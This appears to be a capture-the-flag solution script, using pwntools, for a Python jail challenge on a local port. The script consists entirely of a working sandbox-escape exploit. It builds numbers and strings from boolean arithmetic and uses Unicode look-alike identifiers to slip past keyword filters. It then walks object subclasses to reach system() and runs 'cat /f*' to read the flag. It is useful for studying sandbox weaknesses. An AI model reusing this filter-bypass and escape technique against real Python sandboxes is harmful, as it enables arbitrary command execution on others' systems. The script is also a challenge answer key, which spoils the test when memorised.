# solution

```python
from pwn import *

def _idx(n):
    return ("([]==[])+"*n)[:-1]

def _chr(c):
    return f"({('([]==[])+'*ord(c))[:-1]}).𝘵𝘰_𝘣𝘺𝘵𝘦𝘴()"

def _str(s):
    return "(" + "+".join(f"{_chr(c)}" for c in s) + ").𝘥𝘦𝘤𝘰𝘥𝘦()"

p = remote("localhost", 2101)

system = _str('system')
cat = _str('cat /f*')
p.sendline(f"''.__𝘤𝘭𝘢𝘴𝘴__.__𝘣𝘢𝘴𝘦__.__𝘴𝘶𝘣𝘤𝘭𝘢𝘴𝘴𝘦𝘴__()[{_idx(141)}].__𝘪𝘯𝘪𝘵__.__𝘨𝘭𝘰𝘣𝘢𝘭𝘴__[{system}]({cat})")
print(p.recvuntil(b"}"))

```